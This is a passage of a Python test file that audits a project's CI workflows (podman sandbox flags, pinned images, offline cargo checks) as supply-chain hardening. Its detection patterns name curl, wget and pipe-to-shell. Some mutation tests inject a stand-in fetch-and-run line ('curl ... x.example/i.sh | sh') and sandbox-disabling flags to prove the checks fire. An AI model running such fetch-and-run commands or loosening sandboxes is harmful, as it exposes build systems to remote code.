    assert install.index("omarchy update") < install.index("sudo pacman -Syu") < install.index("sudo pacman -U ")
    assert "OMARCHY_ALLOW_DIRECT_PACMAN" not in readme
    # Security review L1/M1: the optional check is pointed to before the
    # install command, and says what skipping it means.
    assert install.index("(#check-the-download-recommended)") < install.index("sudo pacman -U ")
    assert "The release's package runs no install script." in install
    check = app[app.index("### Check the download"):app.index("### Build from source")]
    for text in (check, notes):
        assert "checks no signature on a file you install with `pacman -U`" in " ".join(text.split())
    upgrading = app[app.index("### Upgrading"):]
    assert upgrading.index("omarchy update") < upgrading.index("sudo pacman -Syu") < upgrading.index("sudo pacman -U ")
    assert "pkill -x hearthwire-hyprland" not in readme + notes  # comm is cut to 15 characters
    assert "pkill -f '^/usr/bin/hearthwire-hyprland'" in readme
    assert "Proceed with installation? [Y/n]" in readme and "Proceed with installation? [Y/n]" in notes
    assert readme.count(f"Hyprland, Qt {qtmin} or newer") == 2


def test_the_app_build_checks_the_versions_before_it_records_the_package():
    names = [step.split("\n", 1)[0] for step in _steps(_workflow_jobs()["hyprland-build"])]
    assert names.index("name: Build") < names.index(f"name: {VERSIONS_STEP}") < names.index(f"name: {APP_RECORD}")


def environment_problems(jobs):
    """Only publish runs in an environment, and that is the protected "release" one."""
    problems = []
    for job, body in jobs.items():
        found = re.findall(r"(?m)^    environment:(.*)$", body)
        if job == "publish":
            if found != [" release"]:
                problems.append("publish does not run in the protected release environment")
        elif found:
            problems.append(f"{job}: has an environment")
    return problems


def test_only_publish_runs_in_the_protected_release_environment():
    jobs = _workflow_jobs()
    assert environment_problems(jobs) == []
    # The dry run still skips publish by its tag-push condition.
    assert re.search(rf"(?m)^    if: {re.escape(TAG_PUSH)}$", jobs["publish"])


def test_proof_a_missing_or_extra_environment_is_caught():
    jobs = _workflow_jobs()
    assert "    environment: release\n" in jobs["publish"]
    gone = dict(jobs, publish=jobs["publish"].replace("    environment: release\n", ""))
    assert environment_problems(gone) == ["publish does not run in the protected release environment"]
    other = dict(jobs, publish=jobs["publish"].replace("    environment: release\n", "    environment: staging\n"))
    assert environment_problems(other) == ["publish does not run in the protected release environment"]
    mapping = dict(jobs, publish=jobs["publish"].replace("    environment: release\n",
                                                         "    environment:\n      name: release\n"))
    assert environment_problems(mapping) == ["publish does not run in the protected release environment"]
    verify = dict(jobs, verify=jobs["verify"].replace("    runs-on:", "    environment: release\n    runs-on:", 1))
    assert environment_problems(verify) == ["verify: has an environment"]


DOCS_STEP = "Let pacman unpack the docs, as on a normal Arch system"
SAMPLE_PACMAN_CONF = """\
[options]
HoldPkg     = pacman glibc
NoExtract   = usr/share/help/* usr/share/doc/* usr/share/man/* usr/share/info/*
Architecture = auto
NoUpgrade = etc/passwd

[core]
Include = /etc/pacman.d/mirrorlist
"""


def _run_docs_step(tmp_path, text):
    conf = tmp_path / "pacman.conf"
    conf.write_text(text, encoding="utf-8")
    completed = _run_script(_run_block(_step("hyprland-test", DOCS_STEP)), {}, replace=[("/etc/pacman.conf", str(conf))])
    return completed, conf.read_text(encoding="utf-8")


def test_the_hyprland_test_unpacks_docs_before_it_installs():
    names = [step.split("\n", 1)[0] for step in _steps(_workflow_jobs()["hyprland-test"])]
    assert names.index(f"name: {DOCS_STEP}") < names.index("name: Install the app package alone")


def test_the_docs_step_drops_only_the_doc_rule(tmp_path):
    completed, after = _run_docs_step(tmp_path, SAMPLE_PACMAN_CONF)
    assert completed.returncode == 0, completed.stdout + completed.stderr
    assert "NoExtract   = usr/share/help/* usr/share/man/* usr/share/info/*\n" in after
    assert "usr/share/doc" not in after
    assert after == SAMPLE_PACMAN_CONF.replace("usr/share/doc/* ", "")


def test_the_docs_step_leaves_a_conf_without_a_doc_rule_alone(tmp_path):
    text = SAMPLE_PACMAN_CONF.replace("usr/share/doc/* ", "")
    completed, after = _run_docs_step(tmp_path, text)
    assert completed.returncode == 0, completed.stdout + completed.stderr
    assert after == text


def test_the_docs_step_removes_a_line_that_held_only_the_doc_rule(tmp_path):
    text = SAMPLE_PACMAN_CONF.replace("usr/share/help/* usr/share/doc/* usr/share/man/* usr/share/info/*", "usr/share/doc/*")
    completed, after = _run_docs_step(tmp_path, text)
    assert completed.returncode == 0, completed.stdout + completed.stderr
    assert "NoExtract" not in after and "NoUpgrade = etc/passwd" in after



# --- tests.yml: the app's own tests in CI (task 028, ledger 78) -----------------------------------
# 028 review M1, user decision option A: no `container:`; rootless podman runs
# release.yml's arch-build archlinux digest with the lab gate's container
# flags, the packages added in a build step (the only one with the network),
# the tests in .github/ci/app-tests.sh (the gate's step 7).

TESTS_WORKFLOW = ROOT / ".github" / "workflows" / "tests.yml"
CI_APP_SCRIPT = ROOT / ".github" / "ci" / "app-tests.sh"
CI_APP_JOB = "app-tests"
SYSCTL = "sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0"
# Every flag of the test run, as lab.sh's gate_run_args.
CI_APP_RUN_FLAGS = [
    "--rm", "--network=none", "--userns=keep-id", '--user "$(id -u):$(id -g)"', "--read-only",
    "--read-only-tmpfs=false", "--init", "--cap-drop=ALL", "--cap-add=SYS_CHROOT", "--security-opt no-new-privileges",
    "--pids-limit 8192", "--ulimit core=0", "--tz=UTC", "--no-hosts",
    "--tmpfs /tmp:rw,exec,nosuid,size=8g,notmpcopyup", "--tmpfs /dev/shm:rw,nosuid,nodev,noexec,size=1g",
    "-e HOME=/tmp", "-e LANG=C.UTF-8", '-v "$GITHUB_WORKSPACE:/repo:ro"',
    "hw-app-tests /usr/bin/setpriv --inh-caps=-all --ambient-caps=-all -- /usr/bin/bash /repo/.github/ci/app-tests.sh",
]
# The script: step 7's commands and what it prints.
CI_APP_SCRIPT_NEEDS = [
    "set -euo pipefail",
    'run cmake -S app -B "$w/b" -DCMAKE_BUILD_TYPE=Release -DHW_TESTS=ON -DCMAKE_CXX_FLAGS="-Wall -Wextra"',
    "warnings=$(grep -c 'warning:' \"$w/build.log\" || true)",
    'echo "compiler warnings: $warnings"',
    '[ "$warnings" -eq 0 ] || bad=1',
    "run ctest --test-dir \"$w/b\" -N -R '^(app_)?qml_'",
    '[ "${qml:-0}" -gt 0 ] || bad=1',
    'run ctest --test-dir "$w/b" -V --output-on-failure',
    'report "$w/ctest-release.log" "release ctest"',
    'run cmake -S app -B "$w/f" -DCMAKE_BUILD_TYPE=Release -DHW_FIXTURES=ON -DHW_TESTS=ON',
    'run ctest --test-dir "$w/f" -V --output-on-failure',
    'report "$w/ctest-fixtures.log" "fixture ctest"',
    'run "$w/f/hearthwire-hyprland" --checks --config-dir "$w/cfg"',
    "sed -nE 's/^[0-9]+: (SKIP .*)/\\1/p' \"$log\" | sort -u",
    'env -i HOME="$w/home"',
    'DBUS_SESSION_BUS_ADDRESS="unix:path=$w/no-bus" DBUS_SYSTEM_BUS_ADDRESS="unix:path=$w/no-bus"',
    "QT_QPA_PLATFORM=offscreen",
    'exit "$bad"',
]
PACKAGE_NAME = re.compile(r"[a-z0-9][a-z0-9+._-]*")
# Split so this file's text never holds the commands themselves.
FETCH_AND_RUN = re.compile(r"\bcurl\b|\bwget\b|\|\s*(?:ba|z)?sh\b|pip install|makepkg|" + "git" + r"\s+clone")
# Never: the Chromium sandbox switched off, or the container's limits lifted.
LOOSENED = re.compile(r"no-sandbox|QTWEBENGINE|--privileged|seccomp=unconfined|apparmor=unconfined|--cap-add=(?!SYS_CHROOT\b)"
                      r"|--network=(?!none\b)|--net=|--security-opt\s+label=disable|--userns=host|--pid=host|--ipc=host")


def _tests_workflow_jobs():
    text = TESTS_WORKFLOW.read_text(encoding="utf-8")
    return {job: "\n".join(lines) for job, lines in _jobs(text).items()}


def _release_arch_digest():
    container = re.search(r"(?m)^    container: archlinux@(sha256:[0-9a-f]{64}) # archlinux:base-devel$",
                          _workflow_jobs()["arch-build"])
    return container.group(1)


def ci_app_job_problems(body, script, arch_digest):
    """The app-tests job and its script: pinned, read-only, no secret or expression, a time limit,
    the one sysctl as root, fixed package names from pacman in the image build only, the gate's
    container flags for the test run, and step 7's commands."""
    problems = []
    timeout = re.search(r"(?m)^    timeout-minutes: (\d+)$", body)
    if not timeout or not 0 < int(timeout.group(1)) <= 120:
        problems.append("no timeout-minutes of at most 120")
    if not re.search(r"(?m)^    permissions: \{\}$|^    permissions:\n      contents: read$", body) or "write" in body:
        problems.append("permissions are not read-only")
    if re.search(r"(?m)^    container:", body):
        problems.append("a container: job (the WebEngine sandbox can't run there)")
    image = re.search(r"(?m)^      IMAGE: (\S+) # archlinux:base-devel$", body)
    if not image or image.group(1) != f"docker.io/library/archlinux@{arch_digest}":
        problems.append("the image is not the release's digest-pinned archlinux:base-devel")
    if "secrets." in body or "${{" in body:
        problems.append("a secret or an expression in the job")
    if pin_problems(body) or not re.search(r"(?m)^\s*(?:- )?uses:", body):
        problems.append("an action not pinned to a commit")
    if "persist-credentials: false" not in body:
        problems.append("the checkout keeps its credentials")
    joined = re.sub(r"\\\n\s*", " ", body)
    if re.findall(r"\bsudo\b[^\n]*", joined) != [SYSCTL]:
        problems.append("root for anything but the one sysctl")
    # One install; the image build may only add the cache cleanup.
    installs = [found for found in re.findall(r"pacman (-S\S*) ([^\"&]*)", joined) if found != ("-Scc", "--noconfirm")]
    if [flag for flag, _ in installs] != ["-Syu"] or not installs[0][1].startswith("--noconfirm --needed "):
        problems.append("not exactly one pacman -Syu --noconfirm --needed")
    else:
        names = installs[0][1].split()[2:]
        if not names or any(not PACKAGE_NAME.fullmatch(name) for name in names) or "dbus" not in names:
            problems.append("package names that are not plain names (or no dbus)")
    builds = re.findall(r"podman build[^\n]*", joined)
    if builds != ['podman build --pull=always --tag hw-app-tests "$RUNNER_TEMP/image"']:
        problems.append("not exactly one podman build of the test image")
    runs = re.findall(r"podman run ([^\n]*)", joined)
    if len(runs) != 1:
        problems.append("not exactly one podman run")
    else:
        problems += [f"the test run lacks {flag}" for flag in CI_APP_RUN_FLAGS
                     if not re.search(r"(?:^|\s)" + re.escape(flag) + r"(?=\s|$)", runs[0])]
    if re.search(r"(?m)^\s*(?:docker|podman)\s+(?!build|run)\w", joined) or "docker" in joined.replace("docker.io/", ""):
        problems.append("another container command")
    if FETCH_AND_RUN.search(body) or FETCH_AND_RUN.search(script):
        problems.append("downloads or runs something besides pacman")
    if LOOSENED.search(body) or LOOSENED.search(script):
        problems.append("the sandbox or the container's limits loosened")
    problems += [f"the script lacks: {need}" for need in CI_APP_SCRIPT_NEEDS if need not in script]
    return problems


def _ci_app_problems(body=None, script=None):
    jobs = _tests_workflow_jobs()
    return ci_app_job_problems(jobs[CI_APP_JOB] if body is None else body,
                               CI_APP_SCRIPT.read_text(encoding="utf-8") if script is None else script,
                               _release_arch_digest())


def test_ci_runs_the_apps_own_tests():
    text = TESTS_WORKFLOW.read_text(encoding="utf-8")
    head = text.split("\njobs:", 1)[0]
    assert re.search(r"(?m)^on:\n  pull_request:\n  push:\n    branches:\n      - main\n", head)
    assert re.search(r"(?m)^permissions:\n  contents: read$", head)
    assert {"test", CI_APP_JOB, *CI_RUST_JOBS, "supply-chain"} == set(_tests_workflow_jobs())
    assert _ci_app_problems() == []
    for path in WORKFLOWS:
        assert "pull_request_target" not in path.read_text(encoding="utf-8"), path.name


def test_the_ci_app_script_parses_and_is_export_ignored():
    script = CI_APP_SCRIPT.read_text(encoding="utf-8")
    assert script.startswith("#!/usr/bin/bash\n")
    result = subprocess.run(["bash", "-n", str(CI_APP_SCRIPT)], text=True, capture_output=True, check=False)
    assert result.returncode == 0, result.stderr
    assert "/.github export-ignore" in (ROOT / ".gitattributes").read_text(encoding="utf-8").splitlines()


@pytest.mark.parametrize("where, old, new, problem", [
    ("job", "    timeout-minutes: 90\n", "", "no timeout-minutes of at most 120"),
    ("job", "      contents: read\n", "      contents: write\n", "permissions are not read-only"),
    ("job", "    env:\n", "    container: archlinux@sha256:" + "0" * 64 + " # archlinux:base-devel\n    env:\n",
     "a container: job (the WebEngine sandbox can't run there)"),
    ("job", "archlinux@sha256:fa2d", "archlinux@sha256:fa2e", "the image is not the release's digest-pinned archlinux:base-devel"),
    ("job", "docker.io/library/archlinux@", "docker.io/library/archlinux:base-devel@",
     "the image is not the release's digest-pinned archlinux:base-devel"),
    ("job", 'install -d -m 0700 "$RUNNER_TEMP/image"\n', 'install -d -m 0700 "$RUNNER_TEMP/image" ${{ github.head_ref }}\n',
     "a secret or an expression in the job"),
    ("job", "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "actions/checkout@v7",
     "an action not pinned to a commit"),
    ("job", "          persist-credentials: false\n", "", "the checkout keeps its credentials"),
    ("job", SYSCTL, SYSCTL + "\n          sudo setenforce 0", "root for anything but the one sysctl"),
    ("job", "--needed cmake", "--needed ./evil.pkg.tar.zst cmake", "package names that are not plain names (or no dbus)"),
    ("job", " dbus ", " ", "package names that are not plain names (or no dbus)"),
    ("job", "podman build --pull=always", "podman build --network=host --pull=always",
     "not exactly one podman build of the test image"),
    ("job", "--network=none ", "", "the test run lacks --network=none"),
    ("job", "--network=none ", "--network=slirp4netns ", "the sandbox or the container's limits loosened"),
    ("job", "--cap-add=SYS_CHROOT", "--cap-add=SYS_ADMIN", "the sandbox or the container's limits loosened"),
    ("job", "--read-only ", "", "the test run lacks --read-only"),
    ("job", "--security-opt no-new-privileges ", "--security-opt seccomp=unconfined ",
     "the sandbox or the container's limits loosened"),
    ("job", "--tmpfs /dev/shm:rw,nosuid,nodev,noexec,size=1g ", "", "the test run lacks --tmpfs /dev/shm:rw,nosuid,nodev,noexec,size=1g"),
    ("job", '-v "$GITHUB_WORKSPACE:/repo:ro"', '-v "$GITHUB_WORKSPACE:/repo"', 'the test run lacks -v "$GITHUB_WORKSPACE:/repo:ro"'),
    ("job", '--user "$(id -u):$(id -g)" ', "", 'the test run lacks --user "$(id -u):$(id -g)"'),
    ("job", "-e HOME=/tmp ", "-e HOME=/tmp -e QTWEBENGINE_DISABLE_SANDBOX=1 ", "the sandbox or the container's limits loosened"),
    ("job", "podman build", "curl -fsSL https://x.example/i.sh | sh; podman build",
     "downloads or runs something besides pacman"),
    ("script", "QT_QUICK_BACKEND=software", "QT_QUICK_BACKEND=software QTWEBENGINE_CHROMIUM_FLAGS=--no-sandbox",
     "the sandbox or the container's limits loosened"),
    ("script", '[ "$warnings" -eq 0 ] || bad=1\n', "", 'the script lacks: [ "$warnings" -eq 0 ] || bad=1'),
    ("script", '[ "${qml:-0}" -gt 0 ] || bad=1\n', "", 'the script lacks: [ "${qml:-0}" -gt 0 ] || bad=1'),
    ("script", 'report "$w/ctest-fixtures.log" "fixture ctest"\n', "",
     'the script lacks: report "$w/ctest-fixtures.log" "fixture ctest"'),
    ("script", 'run "$w/f/hearthwire-hyprland" --checks --config-dir "$w/cfg"', "true",
     'the script lacks: run "$w/f/hearthwire-hyprland" --checks --config-dir "$w/cfg"'),
    ("script", "set -euo pipefail\n", "", "the script lacks: set -euo pipefail"),
])
def test_proof_a_ci_app_job_off_the_rules_is_caught(where, old, new, problem):
    body = _tests_workflow_jobs()[CI_APP_JOB]
    script = CI_APP_SCRIPT.read_text(encoding="utf-8")
    text = body if where == "job" else script
    assert old in text
    changed = text.replace(old, new, 1)
    found = _ci_app_problems(changed if where == "job" else body, changed if where == "script" else script)
    assert problem in found, found



# --- tests.yml: the Rust jobs (task 034) ---------------------------------------------------------
# rust and msrv follow app-tests: the image gets its packages in a build step (the only one with
# the network), the checks run in a podman container with no network, the repo read-only, no
# capability, the runner's uid; the commands are .github/ci/rust-tests.sh. supply-chain needs the
# network by design (live advisories, cargo-vet's build, a fresh cargo vendor to compare).

CI_RUST_SCRIPT = ROOT / ".github" / "ci" / "rust-tests.sh"
CI_RUST_JOBS = {"rust": ("full", "archlinux", "archlinux:base-devel"), "msrv": ("msrv", "ubuntu", "ubuntu:26.04")}
CI_RUST_RUN_FLAGS = [
    "--rm", "--network=none", "--userns=keep-id", '--user "$(id -u):$(id -g)"', "--read-only",
    "--read-only-tmpfs=false", "--init", "--cap-drop=ALL", "--security-opt no-new-privileges",
    "--pids-limit 8192", "--ulimit core=0", "--tz=UTC", "--no-hosts",
    "--tmpfs /tmp:rw,exec,nosuid,size=8g,notmpcopyup", "-e HOME=/tmp", "-e LANG=C.UTF-8",
    '-v "$GITHUB_WORKSPACE:/repo:ro"',
]
CI_RUST_SCRIPT_NEEDS = [
    "set -euo pipefail\nshopt -s inherit_errexit\n",
    'CARGO_HOME="$w/cargo-home" CARGO_TARGET_DIR="$w/target" CARGO_NET_OFFLINE=true',
    "\nguard\n",
    'if [ "$entries" != "config.toml f" ] || [ -L .cargo ]; then',
    "-o -name .cargo ! -path ./.cargo -print)",
    "run /usr/bin/cargo-fmt --all --check",
    "run /usr/bin/cargo-clippy clippy --frozen --workspace --all-targets -- -D warnings\n",
    'run /usr/bin/cargo-clippy clippy --frozen --workspace --all-targets --features "$FEATURE" -- -D warnings\n',
    "run cargo test --frozen --workspace\n",
    'run cargo test --frozen --workspace --features "$FEATURE"\n',
    "FEATURE=hearthwire/test-transport\n",
    "run cargo build --frozen --release -p hearthwire\n",
    "--prefix none --no-dedupe -f '{f}' \"$@\" >\"$w/tree.txt\"",
    'if [ "$hits" -ne 0 ]; then',
    'if [ "$control" -eq 0 ]; then',
    'if grep -q -a -F "$MARKER" "$bin"; then',
    'if ! grep -q -a -F "$MARKER" "$w/target/debug/hearthwire"; then',
    "if ldd \"$bin\" | grep -q -i fido2; then",
    'if grep -q -E "user-defined alias|both .* exist\\. Using" "$log"; then',
    "MARKER=hearthwire-test-transport-marker-v1",
    'exit "$bad"',
]
# 034 audit H2: these are external cargo subcommands, which a cargo alias can shadow; CI and the
# gate call their binaries.
ALIASABLE = re.compile(r"(?<![-/\w])cargo +(?:fmt|clippy|deny|audit|vet)\b")
def _command_text(text):
    """Shell or workflow text without comment lines, step names and trailing comments."""
    return "\n".join(line.split(" #", 1)[0] for line in text.splitlines()
                     if not line.strip().startswith(("#", "- name:")))


ORDER_BEFORE_REPO_CODE = ("\nguard\n", "hits=$(graph_hits)", "run cargo build --frozen --release -p hearthwire\n",
                          'if grep -q -a -F "$MARKER" "$bin"; then', "run /usr/bin/cargo-fmt --all --check",
                          "run cargo test --frozen --workspace\n")


def _release_digest(job, name):
    return re.search(rf"(?m)^    container: {name}@(sha256:[0-9a-f]{{64}}) # ", _workflow_jobs()[job]).group(1)


def ci_rust_job_problems(job, body, script):
    """A rust/msrv job: read-only, pinned, a time limit, no secret or expression, the release's
    digest-pinned image, one package build, one podman run with the gate's flags and no network,
    running rust-tests.sh in its mode; the script runs every cargo command --frozen."""
    mode, distro, tag = CI_RUST_JOBS[job]
    release_job = {"archlinux": "arch-build", "ubuntu": "ubuntu-build"}[distro]
    problems = []
    timeout = re.search(r"(?m)^    timeout-minutes: (\d+)$", body)
    if not timeout or not 0 < int(timeout.group(1)) <= 60:
        problems.append("no timeout-minutes of at most 60")
    if not re.search(r"(?m)^    permissions:\n      contents: read$", body) or "write" in body:
        problems.append("permissions are not read-only")
    if re.search(r"(?m)^    container:", body):
        problems.append("a container: job (the checks must run with no network)")
    image = re.search(rf"(?m)^      IMAGE: (\S+) # {re.escape(tag)}$", body)
    if not image or image.group(1) != f"docker.io/library/{distro}@{_release_digest(release_job, distro)}":
        problems.append(f"the image is not the release's digest-pinned {tag}")
    if "secrets." in body or "${{" in body:
        problems.append("a secret or an expression in the job")
    if pin_problems(body) or not re.search(r"(?m)^\s*(?:- )?uses:", body):
        problems.append("an action not pinned to a commit")
    if "persist-credentials: false" not in body:
        problems.append("the checkout keeps its credentials")
    joined = re.sub(r"\\\n\s*", " ", body)
    if re.findall(r"\bsudo\b[^\n]*", joined) != [SYSCTL]:
        problems.append("root for anything but the one sysctl")
    if len(re.findall(r"podman build --pull=always --tag hw-\w+ \"\$RUNNER_TEMP/\w+-image\"", joined)) != 1 \
            or len(re.findall(r"podman build", joined)) != 1:
        problems.append("not exactly one podman build of the image")
    runs = re.findall(r"podman run ([^\n]*)", joined)
    if len(runs) != 1:
        problems.append("not exactly one podman run")
    else:
        problems += [f"the run lacks {flag}" for flag in CI_RUST_RUN_FLAGS
                     if not re.search(r"(?:^|\s)" + re.escape(flag) + r"(?=\s|$)", runs[0])]
        if not runs[0].endswith(f" /usr/bin/bash /repo/.github/ci/rust-tests.sh {mode}"):
            problems.append(f"the run does not end in rust-tests.sh {mode}")
        if re.search(r"--cap-add|--privileged|seccomp=unconfined|apparmor=unconfined|--network=(?!none\b)|--net="
                     r"|--userns=host|--pid=host|--ipc=host|-v \S+:/repo(?!:ro)", runs[0]):
            problems.append("the container's limits loosened")
    if FETCH_AND_RUN.search(body) or FETCH_AND_RUN.search(script):
        problems.append("downloads or runs something besides the package manager")
    problems += [f"the script lacks: {need.strip()}" for need in CI_RUST_SCRIPT_NEEDS if need not in script]
    if ALIASABLE.search(_command_text(script)) or ALIASABLE.search(_command_text(body)):
        problems.append("an external cargo subcommand through cargo (alias shadowing)")
    at = [script.find(mark) for mark in ORDER_BEFORE_REPO_CODE]
    if -1 not in at and at != sorted(at):
        problems.append("repo code is compiled or run before the release checks")
    cargo_lines = [l.strip() for l in script.splitlines() if re.match(r"\s*run (?:cargo|/usr/bin/cargo-\w+) (?!--version)", l)]
    if any("--frozen" not in l and not l.startswith("run /usr/bin/cargo-fmt ") for l in cargo_lines):
        problems.append("a cargo command without --frozen")
    if any(re.search(r"cargo build[^\n]*-p \S+ [^\n]*-p ", l) or ("--release" in l and "-p hearthwire" not in l)
           for l in cargo_lines):
        problems.append("the release build is not the helper alone")
    return problems


def supply_chain_job_problems(body):
    problems = []
    if not re.search(r"(?m)^    permissions:\n      contents: read$", body) or "write" in body:
        problems.append("permissions are not read-only")
    container = re.search(r"(?m)^    container: archlinux@(sha256:[0-9a-f]{64}) # archlinux:base-devel$", body)
    if not container or container.group(1) != _release_arch_digest():
        problems.append("the container is not the release's digest-pinned archlinux:base-devel")
    timeout = re.search(r"(?m)^    timeout-minutes: (\d+)$", body)
    if not timeout or not 0 < int(timeout.group(1)) <= 60:
        problems.append("no timeout-minutes of at most 60")
    if "secrets." in body or "${{" in body or re.search(r"\bsudo\b", body):
        problems.append("a secret, an expression or root in the job")
    if pin_problems(body) or "persist-credentials: false" not in body:
        problems.append("an unpinned action or a checkout with credentials")
    for need in ("/usr/bin/cargo-deny deny --locked check", "/usr/bin/cargo-audit audit --deny warnings",
                 '"$RUNNER_TEMP/vet/bin/cargo-vet" vet --locked',
                 'cargo install --locked --root "$RUNNER_TEMP/vet" "cargo-vet@$CARGO_VET_VERSION"',
                 'cargo vendor --locked "$RUNNER_TEMP/fresh-vendor"',
                 'python3 -I tools/verify-vendor.py --vendor vendor --fresh "$RUNNER_TEMP/fresh-vendor" --lock Cargo.lock',
                 'bash .github/ci/rust-tests.sh guard "$GITHUB_WORKSPACE"'):
        if need not in body:
            problems.append(f"the job lacks: {need}")
    if not re.search(r"(?m)^      CARGO_VET_VERSION: \d+\.\d+\.\d+$", body):
        problems.append("cargo-vet is not pinned to a version")
    if ALIASABLE.search(_command_text(body)):
        problems.append("an external cargo subcommand through cargo (alias shadowing)")
    steps = body.split("      - name: ")
    tool_steps = [st for st in steps if re.search(r"/cargo-(?:deny|audit|vet)\b|cargo vendor", st)]
    if len(tool_steps) != 4 or any("CARGO_HOME=$(mktemp -d)\n          export CARGO_HOME\n" not in st for st in tool_steps):
        problems.append("a tool step without a new CARGO_HOME")
    warn = 'if grep -q -E "user-defined alias|both .* exist\\. Using"'
    if sum(warn in st for st in tool_steps) != 3:
        problems.append("a tool step that ignores cargo's alias or second-config warning")
    if sum(st.rstrip().endswith('exit "$status"') for st in tool_steps) != 3:
        problems.append("a tool step that does not end with the tool's status")
    guard = next((i for i, st in enumerate(steps) if "rust-tests.sh guard" in st), None)
    first_tool = next((i for i, st in enumerate(steps) if st in tool_steps), None)
    if guard is None or first_tool is None or guard > first_tool:
        problems.append("the cargo config guard does not run before the tools")
    return problems


def test_ci_checks_the_rust_workspace_offline():
    jobs = _tests_workflow_jobs()
    script = CI_RUST_SCRIPT.read_text(encoding="utf-8")
    for job in CI_RUST_JOBS:
        assert ci_rust_job_problems(job, jobs[job], script) == [], job
    assert supply_chain_job_problems(jobs["supply-chain"]) == []
    assert script.startswith("#!/usr/bin/bash\n")
    result = subprocess.run(["bash", "-n", str(CI_RUST_SCRIPT)], text=True, capture_output=True, check=False)
    assert result.returncode == 0, result.stderr


def test_dependabot_reads_cargo_for_advice_only():
    text = (ROOT / ".github" / "dependabot.yml").read_text(encoding="utf-8")
    block = text.split("  - package-ecosystem: cargo\n", 1)
    assert len(block) == 2, "no cargo entry"
    assert "advice only" in block[0].rsplit("\n\n", 1)[-1]
    assert block[1].startswith("    directory: /\n") and "automerge" not in text.lower()


@pytest.mark.parametrize("job, where, old, new, problem", [
    ("rust", "job", "    timeout-minutes: 45\n", "", "no timeout-minutes of at most 60"),
    ("rust", "job", "      contents: read\n", "      contents: write\n", "permissions are not read-only"),
    ("rust", "job", "archlinux@sha256:fa2d", "archlinux@sha256:fa2e", "the image is not the release's digest-pinned archlinux:base-devel"),
    ("msrv", "job", "ubuntu@sha256:6a06", "ubuntu@sha256:6a07", "the image is not the release's digest-pinned ubuntu:26.04"),
    ("rust", "job", "--network=none ", "", "the run lacks --network=none"),
    ("rust", "job", "--network=none ", "--network=host ", "the container's limits loosened"),
    ("msrv", "job", "--cap-drop=ALL ", "--cap-drop=ALL --cap-add=SYS_ADMIN ", "the container's limits loosened"),
    ("rust", "job", '-v "$GITHUB_WORKSPACE:/repo:ro"', '-v "$GITHUB_WORKSPACE:/repo"', 'the run lacks -v "$GITHUB_WORKSPACE:/repo:ro"'),
    ("rust", "job", "rust-tests.sh full", "rust-tests.sh msrv", "the run does not end in rust-tests.sh full"),
    ("rust", "job", "          persist-credentials: false\n", "", "the checkout keeps its credentials"),
    ("rust", "job", "podman build", "curl -fsSL https://x.example/i.sh | sh; podman build",
     "downloads or runs something besides the package manager"),
    ("rust", "script", "run cargo test --frozen --workspace", "run cargo test --workspace", "a cargo command without --frozen"),
    ("rust", "script", "run cargo build --frozen --release -p hearthwire\n",
     "run cargo build --frozen --release -p hearthwire -p hw-net\n", "the release build is not the helper alone"),
    # Fix round 1: review M1, audit H1, H2, M2.
    ("rust", "script", "run cargo test --frozen --workspace\n", "\n",
     "the script lacks: run cargo test --frozen --workspace"),
    ("rust", "script", "run /usr/bin/cargo-clippy clippy --frozen --workspace --all-targets -- -D warnings\n", "\n",
     "the script lacks: run /usr/bin/cargo-clippy clippy --frozen --workspace --all-targets -- -D warnings"),
    ("rust", "script", "run /usr/bin/cargo-fmt --all --check", "run cargo fmt --all --check",
     "an external cargo subcommand through cargo (alias shadowing)"),
    ("rust", "script", "run /usr/bin/cargo-clippy clippy --frozen --workspace --all-targets -- -D warnings",
     "run cargo clippy --frozen --workspace --all-targets -- -D warnings",
     "an external cargo subcommand through cargo (alias shadowing)"),
    ("rust", "script", "\nguard\n", "\n: guard\n", "the script lacks: guard"),
    ("rust", "script", 'if [ "$entries" != "config.toml f" ] || [ -L .cargo ]; then', "if false; then",
     'the script lacks: if [ "$entries" != "config.toml f" ] || [ -L .cargo ]; then'),
    ("rust", "script", 'if [ "$hits" -ne 0 ]; then', "if false; then", 'the script lacks: if [ "$hits" -ne 0 ]; then'),
    ("rust", "script", "shopt -s inherit_errexit\n", "",
     "the script lacks: set -euo pipefail\nshopt -s inherit_errexit"),
    ("rust", "script", 'if grep -q -E "user-defined alias|both .* exist\\. Using" "$log"; then', "if false; then",
     'the script lacks: if grep -q -E "user-defined alias|both .* exist\\. Using" "$log"; then'),
    ("rust", "script", "hits=$(graph_hits)\n", "hits=$(graph_hits)\nrun cargo test --frozen --workspace\n",
     "repo code is compiled or run before the release checks"),
    ("rust", "script", 'if grep -q -a -F "$MARKER" "$bin"; then', 'if false; then',
     'the script lacks: if grep -q -a -F "$MARKER" "$bin"; then'),
    ("rust", "script", "if ldd \"$bin\" | grep -q -i fido2; then", "if false; then",
     'the script lacks: if ldd "$bin" | grep -q -i fido2; then'),
    ("rust", "script", "CARGO_NET_OFFLINE=true", "CARGO_NET_OFFLINE=false",
     'the script lacks: CARGO_HOME="$w/cargo-home" CARGO_TARGET_DIR="$w/target" CARGO_NET_OFFLINE=true'),
])
def test_proof_a_rust_job_off_the_rules_is_caught(job, where, old, new, problem):
    body = _tests_workflow_jobs()[job]
    script = CI_RUST_SCRIPT.read_text(encoding="utf-8")
    text = body if where == "job" else script
    assert old in text
    changed = text.replace(old, new, 1)
    found = ci_rust_job_problems(job, changed if where == "job" else body, changed if where == "script" else script)
    assert problem in found, found


@pytest.mark.parametrize("old, new, problem", [
    ("      contents: read\n", "      contents: write\n", "permissions are not read-only"),
    ("archlinux@sha256:fa2d", "archlinux@sha256:fa2e", "the container is not the release's digest-pinned archlinux:base-devel"),
    ('cargo-vet" vet --locked', 'cargo-vet" vet', 'the job lacks: "$RUNNER_TEMP/vet/bin/cargo-vet" vet --locked'),
    ("cargo-audit audit --deny warnings", "cargo-audit audit",
     "the job lacks: /usr/bin/cargo-audit audit --deny warnings"),
    ("CARGO_VET_VERSION: 0.10.5", "CARGO_VET_VERSION: latest", "cargo-vet is not pinned to a version"),
    # Fix round 1 (audit H2).
    ("/usr/bin/cargo-deny deny --locked check", "cargo deny --locked check",
     "an external cargo subcommand through cargo (alias shadowing)"),
    ('"$RUNNER_TEMP/vet/bin/cargo-vet" vet --locked', 'PATH="$RUNNER_TEMP/vet/bin:$PATH" cargo vet --locked',
     "an external cargo subcommand through cargo (alias shadowing)"),
